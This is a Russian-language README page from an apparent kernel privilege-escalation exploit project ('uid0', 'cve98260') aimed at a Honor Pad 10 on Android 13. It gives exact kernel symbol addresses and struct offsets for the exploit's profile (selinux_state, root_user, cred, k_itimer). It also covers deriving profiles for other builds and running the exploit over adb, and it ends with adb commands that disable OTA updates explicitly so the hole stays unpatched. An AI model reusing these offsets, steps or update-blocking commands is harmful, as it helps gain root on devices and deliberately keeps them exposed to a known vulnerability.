# Устройство и профиль ядра

## Реквизиты

| | |
|---|---|
| Модель | Honor Pad 10, `HEY3-W00` (product `HEY3-W09`), device `HNHEY3-Q1` |
| Прошивка | `10.0.0.136C636E4R104P1`, Android 13 |
| Патч безопасности | 2026-11-01 |
| Ядро | `5.15.194-android13-8-00038-g853eb7b6b965-ab15936612` |
| Сборка ядра | `#1 SMP PREEMPT Fri Jul 24 14:10:46 UTC 2026` |
| GKI-ветка | `aosp_kernel-common-android13-5.15`, ветка `2025-12` |
| CI-артефакт | `ab15936612` (ядро совпадает с устройством байт в байт) |
| SELinux | Enforcing |
| Загрузчик | locked, разделы не изменяются |

`uname -r` на устройстве должен совпадать со строкой `release` в профиле **полностью**: по ней выбирается запись в `src/kernel_profile.h`.

## Значения профиля

| Поле | Значение | Откуда |
|---|---|---|
| `timer_site` | `0xffffffc00827e288` | `do_timer_create+0xa0` → `bl kmem_cache_alloc` в точном `vmlinux` |
| `timer_low21` | `0x7e288` | адрес возврата `& 0x1fffff` |
| `cred_low21` | `0x18a6dc` | `prepare_creds+0x20` → `bl kmem_cache_alloc` |
| `selinux_state` | `0xffffffc00adbad88` | `System.map` |
| `root_user` | `0xffffffc00ab32770` | `System.map` |
| `init_user_ns` | `0xffffffc00acde2d0` | `System.map` |
| `init_groups` | `0xffffffc00ab33b28` | `System.map` |
| `init_ucounts` | `0xffffffc00ab33ff0` | `System.map` |
| `cred` | 0xb0, `uid` +4 | BTF |
| `k_itimer` | 0x108, node +0x78 | BTF |
| `task_struct` | `cred` +0x798, `posix_cputimers` +0x738 | BTF |

Машинночитаемая копия — [profiles/hey3-w09_5.15.194.json](../profiles/hey3-w09_5.15.194.json).

## Как снять профиль для другой сборки

1. Достать точный `vmlinux` (ELF с `.BTF` и символами) и `System.map` для **той же** сборки ядра. Для GKI это CI-артефакт AOSP (`kernel_aarch64`), для OEM — образ boot с символами, если он публикуется.
2. Достать `kernel.config` (`/proc/config.gz` на устройстве или рядом с артефактом).
3. Прогнать `scripts/adapt.py` из upstream-проекта:

   ```bash
   python3 scripts/adapt.py --vmlinux vmlinux.elf --config kernel.config \
       --release "$(adb shell uname -r)"
   ```

   В `adaptation.json` появятся `timer_site`, `cred_low21`, `selinux_state`, `root_user`, `init_*`.
4. Проверить офсеты структур по BTF (в upstream есть `btfdump.py`): `struct cred` (размер и `uid`), `struct k_itimer` (размер и `timerqueue` node), `task_struct` (`cred`, `posix_cputimers`).
5. Добавить запись в таблицу `cve98260_profiles[]` в `src/kernel_profile.h` с `verified = 0`, собрать и прогнать `./uid0 --check`. Только после успешного plant'а ставить `verified = 1`.

## Как проверить, что профиль подходит

```bash
adb push out/uid0 /data/local/tmp/cve98260/uid0
adb shell "chmod 755 /data/local/tmp/cve98260/uid0; /data/local/tmp/cve98260/uid0 --check"
```

Ожидаемый вывод:

```
[precheck] uid0: release=5.15.194-android13-8-00038-g853eb7b6b965-ab15936612 machine=aarch64 page=4096 uid=2000 euid=2000
[precheck] tracefs: kmem=ok trace_pipe_raw=ok trigger=ok tracing_on=ok
[precheck] verdict: profile match: Honor Pad 10 HEY3-W00 5.15.194 GKI (verified)
```

`--check` ничего не триггерит: только читает `uname`, `getprop`-подобные поля и проверяет доступность tracefs.

## Почему tracefs работает из `shell`

`uid0` запускается из `adb shell` (uid 2000, `u:r:shell:s0`). На этой прошивке `shell` имеет доступ к `/sys/kernel/tracing` (в том числе `trace_pipe_raw`, `buffer_size_kb`, `events/.../enable`), а также может открывать `/proc/<pid>/mem` собственных процессов. Если на другой прошивке это закрыто — эксплойт потребует другой точки запуска.

## Заморозка OTA

Чтобы прошивка не обновилась и не закрыла дырку, автообновление отключено (обратимо, переживает ребут):

```bash
adb shell settings put global ota_disable_automatic_update 1
adb shell pm disable-user --user 0 com.hihonor.ouc
adb shell pm disable-user --user 0 com.hihonor.systemappsupdater
adb shell pm disable-user --user 0 com.hihonor.android.upgradeguide
adb shell pm disable-user --user 0 com.google.android.configupdater
```
